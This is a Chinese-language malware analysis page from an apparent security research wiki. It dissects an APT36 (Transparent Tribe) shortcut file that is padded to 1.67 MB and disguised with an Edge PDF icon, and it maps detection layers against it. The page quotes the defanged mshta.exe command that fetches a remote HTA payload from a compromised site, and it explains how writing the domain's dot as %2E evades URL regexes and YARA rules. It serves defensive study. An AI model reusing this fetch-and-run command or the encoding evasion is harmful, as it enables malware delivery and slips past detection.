---
title: "APT 2026-02 巴基斯坦 APT36（Transparent Tribe）1.67 MB 膨胀 LNK（mshta.exe 域名百分号编码 %2E 绕过正则实样）"
type: sample-analysis
track: "APT攻击"
platform: "Windows"
family: "APT36-MshtaPercent2E-LNK"
sha256: "5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14"
first_seen: "2026-02-12"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\5294335645605429\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip"
parent_page: "[APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马.md"
attack_surface: ["Windows-LNK-MSHTA-RemoteExec", "Geopolitical-SouthAsia-Spearphishing"]
coercion_mechanisms: ["msedge-pdf-icon-masquerade"]
evasion_techniques: ["url-hostname-percent2e-dot-encoding-bypass", "167mb-padded-lnk-file-evasion", "mshta-remote-hta-execution"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# APT 2026-02 巴基斯坦 APT36（Transparent Tribe）1.67 MB 膨胀 LNK（mshta.exe 域名百分号编码 %2E 绕过正则实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` |
| **归档 SHA-256（MalwareBazaar）** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` |
| **原始文件名 / 类型** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` / `lnk`（`1,679,049` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `APT36-MshtaPercent2E-LNK` |
| **首次捕获日期 / 情报标签** | `2026-02-12` / `APT36, lnk` |
| **本地解包实样路径** | [5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/5294335645605429/5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\5294335645605429\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk`) |
| **本地原始加密归档路径** | [5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip`) |
| **挂载父页面** | [[[APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马]] |

## 2. 实样深度逆向摘要

2026-02-12 实时捕获的巴基斯坦关联 **`APT36`（Transparent Tribe）** 1.67 MB 膨胀快捷方式实样（`52943356`，伪装为 `msedge.exe` PDF 图标）。样本在指向 `C:\Windows\System32\mshta.exe` 的远程参数中耍出精巧的 **URL 主机名百分号编码逃逸**——刻意把域名中的点号 `.` 改写成 **`%2E`**（**`"hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal"`**，并衔接 `& cl%2Eexe`），令 Windows `mshta.exe` 顺利解析访问被黑医药网站载荷，却直接击穿只匹配标准明文点分域名的正则提取器与 YARA 规则！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `1,679,049` 字节
- **文件头魔数**：`0x4c000000`
- **提取网络指标（已去活）**：`hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal`
- 域名百分号编码 `%2E` 实证：LNK 参数实测提取 `mshta[.]exe` + `"hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal" & cl%2Eexe` + Edge 图标伪装，且整个 `.lnk` 被填充至 1,679,049 字节。

## 4. 真实诱导与攻击链还原

以伪装 Edge PDF 图标的 1.67 MB `.lnk` 投递印度政府/防务目标 -> 凭借 `%2E` 域名编码绕过静态 URL 正则 -> 双击由 `mshta.exe` 拉取被控医药站点托管的远端 HTA 植入 `CrimsonRAT`/后门。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 在解析 `.lnk` 命令行前强制执行 URL 百分号解码（`%2E -> .`），并对含 `%2E` 域名编码的 `mshta.exe` 快捷方式直接 100% 静态判黑；`HSDR` 拦截 `mshta.exe` 访问外网远程载荷。
